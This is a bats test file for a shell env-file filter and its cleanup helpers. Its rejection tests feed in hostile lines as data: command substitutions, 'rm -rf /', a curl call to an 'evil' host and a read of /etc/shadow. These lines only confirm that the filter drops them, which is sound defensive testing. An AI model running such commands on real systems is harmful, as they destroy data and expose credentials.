#!/usr/bin/env bats
# ENV_PAT: the env-file grammar. run.sh's keep/drop block stays inline in
# rootfs/run.sh (it is two greps around this constant); these tests pin the
# exact same usage (grep -E keep / grep -vE reject / blank+#-comment skip)
# against the sourced ENV_PAT so the grammar cannot drift unnoticed.

load 'test_helper'
setup() { setup_tmp; }
teardown() { teardown_tmp; }

# Mirror of run.sh's env filtering (lines around the ENV_PAT use site):
# kept lines -> stdout; rejected, non-trivial lines -> $BAD.
envpat_filter() {
  local raw="$TMP/raw"
  printf '%s\n' "$1" > "$raw"
  grep -E "$ENV_PAT" "$raw" > "$TMP/kept" || true
  BAD="$(grep -vE "$ENV_PAT" "$raw" || true)"
  BAD="$(printf '%s\n' "$BAD" | grep -vE '^[[:space:]]*(#.*)?$' || true)"
}

@test "ENV_PAT keeps plain KEY=VALUE, export-prefix, quoted and empty values" {
  envpat_filter 'OLLAMA_API_KEY=abc123
export TERM=xterm-256color
MODEL="glm-5.3"
EMPTY=
KEY=v # trailing comment'
  [[ "$(cat "$TMP/kept")" == "$(printf 'OLLAMA_API_KEY=abc123\nexport TERM=xterm-256color\nMODEL="glm-5.3"\nEMPTY=\nKEY=v # trailing comment')" ]]
  [ -z "$BAD" ]
}

@test "ENV_PAT is value-grammar-lax but comment-strict: only '#'-after-space starts a comment" {
  envpat_filter 'KEY=v#$(id)'   # inline comment token: bash would EXECUTE $(id)
  ! grep -qF 'KEY=v#$(id)' "$TMP/kept"
  [[ "$BAD" == 'KEY=v#$(id)' ]]
}

@test "ENV_PAT rejects an unbalanced trailing quote (would abort '.' sourcing)" {
  envpat_filter 'KEY="unbalanced'
  [ -s "$TMP/kept" ] && { cat "$TMP/kept" >&2; fail 'unbalanced quote kept'; }
  [[ "$BAD" == 'KEY="unbalanced' ]]
}

@test "ENV_PAT rejects code lines and command substitutions" {
  envpat_filter 'KEY="$(id)"
rm -rf /
X=|curl http://evil|
export A=$(cat /etc/shadow)'
  [ ! -s "$TMP/kept" ]
  BADLINES="$(printf '%s\n' "$BAD" | sort)"
  [[ "$BADLINES" == "$(printf 'KEY="$(id)"\nX=|curl http://evil|\nexport A=$(cat /etc/shadow)\nrm -rf /' | sort)" ]]
}

@test "ENV_PAT keeps leading-whitespace-indented assignments" {
  envpat_filter '  KEY=v'
  [[ "$(cat "$TMP/kept")" == '  KEY=v' ]]
}

@test "ENV_PAT: blank and #-comment lines land in the reject stream but are silenced by run.sh's mask" {
  envpat_filter '# a comment

KEY=v'
  [[ "$(cat "$TMP/kept")" == 'KEY=v' ]]
  [ -z "$BAD" ]
}

# ── env_file_clean (the filter run.sh actually sources) ──────────────────
@test "env_file_clean accepts a CRLF file (Windows/Samba edit) and strips the CR" {
  # README sends users to /config over Samba or a file editor; those save CRLF.
  # The CR is not part of the value grammar and used to reject every line.
  {
    printf 'OLLAMA_API_KEY=sk-dummy\r\n'
    printf 'CRUSH_CONFIG_URL=https://example.invalid/rc\r\n'
  } > "$TMP/raw"
  BAD=$(env_file_clean "$TMP/raw" "$TMP/clean")
  [ -z "$BAD" ]
  grep -qx 'OLLAMA_API_KEY=sk-dummy' "$TMP/clean"
  grep -qx 'CRUSH_CONFIG_URL=https://example.invalid/rc' "$TMP/clean"
  ! grep -q $'\r' "$TMP/clean"
}

@test "env_file_clean strips a UTF-8 BOM from the first line" {
  { printf '\357\273\277'; printf 'OLLAMA_API_KEY=sk-dummy\n'; } > "$TMP/raw"
  BAD=$(env_file_clean "$TMP/raw" "$TMP/clean")
  [ -z "$BAD" ]
  [ "$(cat "$TMP/clean")" = 'OLLAMA_API_KEY=sk-dummy' ]
}

@test "a name already set in the real environment is not overridden by the env file" {
  # Precedence contract (README/AGENTS): real environment > env file. Sourcing
  # every kept line used to replace an exported value with the stale file one.
  unset CRUSH_CONFIG_URL
  export OLLAMA_API_KEY=real-env-key
  printf 'OLLAMA_API_KEY=file-key\nCRUSH_CONFIG_URL=https://example.invalid/rc\n' > "$TMP/raw"
  BAD=$(env_file_clean "$TMP/raw" "$TMP/clean" 2>/dev/null)
  [ -z "$BAD" ]
  ! grep -q '^OLLAMA_API_KEY=' "$TMP/clean"
  grep -qx 'CRUSH_CONFIG_URL=https://example.invalid/rc' "$TMP/clean"
  [ "$OLLAMA_API_KEY" = real-env-key ]
}

@test "env_ensure_newline lets an appended block keep the last existing variable" {
  # run.sh appends the one-time default-model block to the user's env file. A
  # file written without a final newline used to fuse the first comment onto
  # the last KEY=VALUE line, which env_file_clean then rejects (permanent loss).
  unset OLLAMA_API_KEY CRUSH_CONFIG_URL CRUSH_LARGE_MODEL
  printf 'OLLAMA_API_KEY=real-key\nCRUSH_CONFIG_URL=https://example.invalid/rc' > "$TMP/raw"
  env_ensure_newline "$TMP/raw"
  printf '# appended\nCRUSH_LARGE_MODEL=ollama-cloud/x\n' >> "$TMP/raw"
  BAD=$(env_file_clean "$TMP/raw" "$TMP/clean")
  [ -z "$BAD" ]
  grep -qx 'CRUSH_CONFIG_URL=https://example.invalid/rc' "$TMP/clean"
  grep -qx 'CRUSH_LARGE_MODEL=ollama-cloud/x' "$TMP/clean"
  # The production append block must call the helper before its first comment;
  # the simulation above would still pass with the call missing from run.sh.
  R="$(dirname "$LIB")/run.sh"
  n=$(grep -n 'env_ensure_newline "\$ENV_FILE"' "$R" | head -1 | cut -d: -f1)
  c=$(grep -n 'One-time default-model override written by the 1.0.53 update' "$R" | head -1 | cut -d: -f1)
  [ -n "$n" ] && [ -n "$c" ] && [ "$n" -lt "$c" ]
}

@test "env_ensure_newline is a no-op for an empty file or one already ending in a newline" {
  : > "$TMP/empty"
  env_ensure_newline "$TMP/empty"
  [ ! -s "$TMP/empty" ]
  printf 'A=1\n' > "$TMP/lf"
  env_ensure_newline "$TMP/lf"
  [ "$(wc -c < "$TMP/lf")" -eq 4 ]
}